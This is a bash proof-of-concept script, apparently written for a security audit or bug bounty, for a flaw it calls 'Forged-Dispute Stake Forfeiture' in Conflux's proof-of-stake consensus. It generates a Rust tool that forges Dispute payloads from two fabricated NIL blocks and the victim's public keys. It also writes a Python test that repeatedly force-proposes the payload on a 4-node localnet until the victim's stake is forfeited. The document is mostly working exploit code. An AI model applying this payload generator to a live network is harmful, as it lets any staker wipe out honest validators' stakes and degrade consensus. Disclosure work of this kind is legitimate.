#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet. Harness version: RACE (voting stays ON).
#
# Evidence-based design (from node0/pos.log of earlier runs):
#   stop_voting() lives in safety-rules and sets is_voting=false, which
#   disables the signing machinery force_propose depends on. The log showed
#       choose_proposal_to_vote: None, data=None
#       SyncInfo[HQC: 1, HCC: 0, HTC: None], round frozen at 2, committed 0
#   => NEVER stop voting here. Inject while honest consensus runs, so honest
#      validators vote our block into a QC and commit it normally.
# ============================================================================
set -euo pipefail

ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"
export ROOT_DIR

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " harness version: RACE-2026-12-23 (voting stays ON)"
echo "=================================================================="
echo ""

# ---------------------------------------------------------------------------
# [1/6] toolchain
# ---------------------------------------------------------------------------
echo "[1/6] Checking toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing (https://rustup.rs)"; exit 1; }
echo "    cargo: $(cargo --version)"

# ---------------------------------------------------------------------------
# [2/6] build node binaries + correct target symlink
# ---------------------------------------------------------------------------
echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
# rm first: `ln -sf` into an existing real dir nests build/ inside target/
rm -rf "$ROOT_DIR/target"
ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }
echo "    Build complete"

# ---------------------------------------------------------------------------
# [3/6] python env (3.11 required: coincurve/ckzg have no 3.14 wheels)
# ---------------------------------------------------------------------------
echo "[3/6] Setting up Python environment..."
if [ ! -d .venv ]; then
    command -v uv >/dev/null || { echo "ERROR: install uv (https://docs.astral.sh/uv/)"; exit 1; }
    uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    venv python: $(python --version)"
if [ -f dev-support/requirements.txt ]; then
    if command -v uv >/dev/null; then
        uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
    else
        pip install -r dev-support/requirements.txt
    fi
fi

# ---------------------------------------------------------------------------
# [4/6] Rust helper: emits {"address": 32-byte PoS addr, "payload": JSON}
# ---------------------------------------------------------------------------
echo "[4/6] Creating Rust helper (JSON address + payload)..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"

cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Emit forged NIL-block Dispute payload (JSON) + the victim's 32-byte PoS address.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 {
        eprintln!("Usage: {} <bls_hex> <vrf_hex> <epoch> <round>", a[0]);
        std::process::exit(1);
    }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls key");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf key");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");

    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr,
        bls_pub_key: bls,
        vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(),
            bcs::to_bytes(&nb).unwrap(),
        )),
    });

    let mut addr_hex = String::from("0x");
    for b in addr.as_ref() { addr_hex.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": addr_hex, "payload": payload }));
}
RUST_EOF

echo "    Building dispute_payload_gen..."
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )
echo "    Helper built"

# ---------------------------------------------------------------------------
# [5/6] Python PoC test  (NO stop_voting anywhere)
# ---------------------------------------------------------------------------
echo "[5/6] Creating Python PoC test (RACE harness)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PYTHON_EOF'
"""
LOCALNET PoC - Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1).

Any registered staker can forfeit a validator's stake using two FABRICATED NIL
blocks (round-0 QCs, no signatures). No victim key material, no real equivocation.

Why voting is NEVER stopped here (evidence: node0/pos.log of earlier runs):
  stop_voting() lives in safety-rules and sets is_voting=false, disabling the
  signing machinery force_propose relies on. The log then showed
      choose_proposal_to_vote: None, data=None
      SyncInfo[HQC: 1, HCC: 0, HTC: None], round frozen at 2, committed_round 0
  i.e. no candidate ever exists and the round never advances.
  Instead we inject while honest consensus runs: honest validators vote our
  block into a QC and commit it through the normal path.
"""
import os, json, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

HARNESS = "RACE-2026-12-23 (voting stays ON)"


class DisputeForfeitPoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()      # default config => CIP-173 inert (vulnerable)

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return DisputeForfeitPoC


def gen(bls_hex, vrf_hex, epoch, round_num):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls_hex, vrf_hex, str(epoch), str(round_num)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    print("\n" + "=" * 80)
    print("FINDING 1: Forged-Dispute Stake Forfeiture")
    print(f"harness version: {HARNESS}")
    print("=" * 80, flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    v = infos[0]
    epoch = int(client.pos_status()["epoch"], 0)
    g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
    victim_addr, payload = g["address"], g["payload"]

    def avail():
        return int(client.pos_get_account(victim_addr)["status"]["availableVotes"], 0)

    print("\n" + "=" * 80 + "\nBEFORE EXPLOIT\n" + "=" * 80)
    b = client.pos_get_account(victim_addr)["status"]
    print(f"victim PoS address: {victim_addr}")
    print(f"  available={int(b['availableVotes'],0)} locked={int(b['locked'],0)} "
          f"unlocked={int(b['unlocked'],0)} forfeited={int(b['forfeited'],0)}")
    cb = node0.pos_getCommittee()["currentCommittee"]
    power_before = int(cb["totalVotingPower"], 0)
    print(f"  committee members={len(cb['nodes'])} total_power={power_before}")
    assert avail() > 0

    print("\n" + "=" * 80)
    print("ATTACK - voting stays ON; race force_propose each round")
    print("=" * 80)
    print("  evidence: 2 fabricated NIL blocks, round-0 QCs, victim PUBLIC keys only")
    print(f"  attack start (UTC): {datetime.datetime.utcnow().isoformat()}", flush=True)

    landed = False
    for attempt in range(60):
        blocks = sorted(client.pos_get_consensus_blocks(),
                        key=lambda x: int(x["round"], 16), reverse=True)
        # two highest blocks as parent candidates: one carries the HQC,
        # the other may still be an uncertified candidate
        for p in blocks[:2]:
            parent, pr = p["hash"], int(p["round"], 16)
            for n in nodes:
                try:
                    n.test_posForcePropose(hex(pr + 1), parent, [payload])
                except Exception:
                    pass          # not the eligible VRF proposer this round
        client.generate_empty_blocks(2)
        if avail() == 0:
            print(f"  dispute COMMITTED after attempt {attempt + 1}", flush=True)
            landed = True
            break
        if (attempt + 1) % 10 == 0:
            print(f"  ...attempt {attempt + 1}/60, available={avail()}", flush=True)
        time.sleep(0.3)

    assert landed, "dispute never committed - inspect node0/pos.log"

    print("\n" + "=" * 80 + "\nAFTER EXPLOIT\n" + "=" * 80)
    a = client.pos_get_account(victim_addr)["status"]
    print(f"  available={int(a['availableVotes'],0)} forfeited={int(a['forfeited'],0)} "
          f"unlocked={int(a['unlocked'],0)}")
    # NOTE: forfeited() is still 0 here; it only grows at withdrawal maturity.
    assert int(a["availableVotes"], 0) == 0

    print("\n" + "=" * 80 + "\nIMPACT - committee at next term\n" + "=" * 80)
    client.generate_empty_blocks(120); time.sleep(5)
    ca = node0.pos_getCommittee()["currentCommittee"]
    power_after = int(ca["totalVotingPower"], 0)
    print(f"  committee total_power {power_before} -> {power_after}")
    assert power_after < power_before
    print("\nRESULT: VULNERABILITY CONFIRMED on a 4-node network\n", flush=True)
PYTHON_EOF

# self-check: the old harness must be gone
if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
    echo "ERROR: old harness detected in generated test - aborting"; exit 1
fi
echo "    Test created (self-check passed: no stop_voting)"

# ---------------------------------------------------------------------------
# [6/6] run
# ---------------------------------------------------------------------------
echo "[6/6] Running PoC on 4-node localnet..."
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" \
    --tb=short --conflux-nocleanup
